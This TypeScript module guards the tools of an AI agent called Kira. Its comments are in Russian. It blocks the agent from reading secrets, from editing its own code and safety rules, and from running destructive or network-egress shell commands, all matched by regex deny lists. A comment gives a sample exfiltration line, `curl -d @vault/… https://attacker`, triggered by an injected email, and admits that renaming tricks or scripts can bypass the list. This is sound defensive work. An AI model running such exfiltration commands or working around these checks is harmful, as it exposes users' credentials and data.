// Детерминированный барьер инструментов хоста (Zero-Trust к самой LLM):
// закрывает чтение секретов (.env, gateway-secrets, SSH/OAuth-ключей), запись в код
// самой Киры / шлюза и обход Policy Gateway через прямой вызов gws/ssh/curl.
// Импортирует ТОЛЬКО node:path — без файловых дескрипторов и без рёбер за пределы agent/.
import { basename, resolve, sep } from "node:path";

export type FileAccessOp = "read" | "write" | "search";

const ALWAYS_BLOCKED_SEGMENTS = new Set([
  "gateway-secrets",
  "gateway-data",
  ".kira-internal",
]);

const SAFE_MODE_READ_BLOCKED_SEGMENTS = new Set([".ssh", "gws"]);

const SAFE_MODE_WRITE_PROTECTED_TREES = new Set([
  "agent",
  "scripts",
  "services",
  "packages",
  "bin",
  "docker",
  "deploy",
]);

const SAFE_MODE_WRITE_PROTECTED_FILES = new Set([
  "Dockerfile",
  "docker-compose.yml",
  "kira-ctl.sh",
  "install.sh",
  "install.ps1",
  "package.json",
  "package-lock.json",
]);

export function isSafeModeActive(
  env: NodeJS.ProcessEnv = process.env,
): boolean {
  return env.KIRA_SAFE_MODE === "1" || env.KIRA_POLICY_GATEWAY === "1";
}

function isDotEnvSecret(name: string): boolean {
  if (name === ".env.example") return false;
  return name === ".env" || name.startsWith(".env.") || name.endsWith(".env");
}

export function checkSafeFilePath(
  targetPath: string,
  op: FileAccessOp,
  env: NodeJS.ProcessEnv = process.env,
  projectRoot: string = process.cwd(),
): string | null {
  const abs = resolve(targetPath);
  const parts = abs.split(sep).filter(Boolean);
  const base = basename(abs);

  // 1. Всегда закрытые директории и токены шлюза (даже вне KIRA_SAFE_MODE)
  if (
    parts.some((seg) => ALWAYS_BLOCKED_SEGMENTS.has(seg)) ||
    base === "policy-admin.token"
  ) {
    return `🛡 Доступ к "${targetPath}" заблокирован host-guard: изолированные секреты Policy Gateway недоступны агенту.`;
  }

  if (!isSafeModeActive(env)) return null;

  // 2. В Safe Mode закрываем чтение/запись .env и ключевых хранилищ
  if (isDotEnvSecret(base)) {
    return `🛡 Доступ к "${base}" заблокирован host-guard (KIRA_SAFE_MODE=1): секреты окружения изолированы от LLM.`;
  }
  if (
    base === "telegram-userbot.session" ||
    base === "telegram-userbot.token" ||
    parts.some((seg) => SAFE_MODE_READ_BLOCKED_SEGMENTS.has(seg))
  ) {
    return `🛡 Доступ к "${targetPath}" заблокирован host-guard: ключи и сессии управляются только через Policy Gateway.`;
  }

  // 3. Запрет перезаписи собственного кода Киры и правил безопасности
  if (op === "write") {
    const rootAbs = resolve(projectRoot);
    if (abs.startsWith(`${rootAbs}${sep}`)) {
      const relParts = abs.slice(rootAbs.length + 1).split(sep);
      const top = relParts[0] ?? "";
      if (
        SAFE_MODE_WRITE_PROTECTED_TREES.has(top) ||
        (relParts.length === 1 && SAFE_MODE_WRITE_PROTECTED_FILES.has(top))
      ) {
        return `🛡 Запись в системный путь "${targetPath}" заблокирована host-guard: агент не может изменять собственный код и правила защиты.`;
      }
    }
  }

  return null;
}

const ALWAYS_DENIED_BASH: ReadonlyArray<readonly [RegExp, string]> = [
  [/\bPOLICY_ADMIN_TOKEN\b/u, "обращение к POLICY_ADMIN_TOKEN запрещено"],
  [
    /gateway-secrets|\.kira-internal|\.runtime\.env\b|tokens\.env\b/u,
    "доступ к изолированным секретам шлюза и контейнера из bash запрещён",
  ],
  [
    /\/admin\/v1\/actions\//u,
    "прямое обращение к админ-контуру Policy Gateway из bash запрещено",
  ],
  [
    /\brm\s+-[A-Za-z]*r[A-Za-z]*f[A-Za-z]*\s+\/(?:\s|$|\*)/u,
    "деструктивная команда rm -rf / заблокирована",
  ],
  [/\bmkfs(?:\.[A-Za-z0-9_]+)?\b/u, "форматирование ФС (mkfs) заблокировано"],
];

const SAFE_MODE_DENIED_BASH: ReadonlyArray<readonly [RegExp, string]> = [
  [
    /(?:^|[;&|(\s])gws(?:\s|$)/u,
    "прямой вызов gws в bash отключён — используй инструменты connection__policy-gateway__gmail_* / calendar_* / drive_*",
  ],
  [
    /(?:^|[;&|(\s])(?:ssh|scp|sftp)(?:\s|$)/u,
    "прямой вызов ssh/scp в bash отключён — используй connection__policy-gateway__ssh_exec (с подтверждением владельца)",
  ],
  [
    /(?:^|[\s"'/])\.env(?:\.[A-Za-z0-9_-]+)?(?=$|[\s"';&|)])/u,
    "чтение и изменение .env из bash закрыто в KIRA_SAFE_MODE=1",
  ],
  [
    /127\.0\.0\.1:8724|telegram-userbot\.(?:session|token)/u,
    "прямой доступ к прокси личного Telegram в обход Policy Gateway запрещён",
  ],
  [
    /\brm\s+-[A-Za-z]*r[A-Za-z]*f[A-Za-z]*\s+(?:~|\$HOME)(?:\/|\s|$)/u,
    "удаление домашней директории заблокировано",
  ],
  [/\bchmod\s+-R\s+777\b/u, "рекурсивный chmod 777 заблокирован"],
];

// Сетевой выход из bash. Сеть агенту даёт web_fetch / web_search (через входной гейт)
// и Policy Gateway; сырой curl/wget/nc из шелла — это канал эксфильтрации в обход
// обоих (письмо с инъекцией → `curl -d @vault/… https://attacker`).
// ВАЖНО: это список запретов по тексту команды, а не сетевая граница. Его можно
// обойти (собрать имя из переменных, написать скрипт в файл и запустить), поэтому
// настоящая граница — ограничение egress на уровне контейнера/хоста (ADR-0005).
const EGRESS_REASON =
  "сетевые утилиты в bash отключены (канал эксфильтрации) — для веба используй web_fetch / web_search, для почты и сервисов — инструменты Policy Gateway";

const SAFE_MODE_EGRESS_BASH: readonly RegExp[] = [
  // curl, wget и сырые сокеты — как имя команды (в т. ч. /usr/bin/curl, $(curl …), `curl`).
  /(?:^|[;&|(\s`/])(?:curl|wget|nc|ncat|netcat|socat|telnet|ftp|tftp|aria2c|lynx|w3m|httpie|xh)(?=$|[\s;&|)`<>])/u,
  // bash-перенаправление в сеть: exec 3<>/dev/tcp/host/port
  /\/dev\/(?:tcp|udp)\//u,
  // Сетевые однострочники интерпретаторов: python -c 'urllib…', node -e 'fetch(…)'.
  /(?:^|[;&|(\s`/])(?:python[0-9.]*|node|nodejs|bun|deno|perl|ruby|php)\b[^\n]*?(?:urllib|\brequests\b|http\.client|httpx|aiohttp|\bsocket\b|\bfetch\s*\(|\bhttps?\.(?:get|request)\b|XMLHttpRequest|LWP::|HTTP::Tiny|IO::Socket|Net::HTTP|open-uri|curl_exec|file_get_contents\s*\(\s*["']?(?:https?|ftp):)/u,
];

/** Снимает кавычки и обратные слэши, чтобы `c''url`, `"cu"rl`, `\curl` не проходили мимо. */
function deobfuscate(command: string): string {
  return command.replace(/["'\\]/gu, "");
}

export function checkBashCommand(
  command: string,
  env: NodeJS.ProcessEnv = process.env,
): string | null {
  for (const [pattern, reason] of ALWAYS_DENIED_BASH) {
    if (pattern.test(command)) {
      return `🛡 Команда заблокирована host-guard: ${reason}.`;
    }
  }
  if (!isSafeModeActive(env)) return null;

  // Разрешаем безвредное упоминание .env.example
  const sanitizedForEnvCheck = command.replaceAll(
    ".env.example",
    "env_example",
  );
  for (const [pattern, reason] of SAFE_MODE_DENIED_BASH) {
    if (pattern.test(sanitizedForEnvCheck)) {
      return `🛡 Команда заблокирована host-guard (KIRA_SAFE_MODE=1): ${reason}.`;
    }
  }
  const plain = deobfuscate(command);
  for (const pattern of SAFE_MODE_EGRESS_BASH) {
    if (pattern.test(command) || pattern.test(plain)) {
      return `🛡 Команда заблокирована host-guard (KIRA_SAFE_MODE=1): ${EGRESS_REASON}.`;
    }
  }
  return null;
}

export function scrubbedBashEnv(
  env: NodeJS.ProcessEnv = process.env,
): NodeJS.ProcessEnv {
  const copy: NodeJS.ProcessEnv = { ...env, KIRA_AGENT_TURN: "1" };
  delete copy.POLICY_ADMIN_TOKEN;
  delete copy.GATEWAY_USERBOT_TOKEN;
  return copy;
}
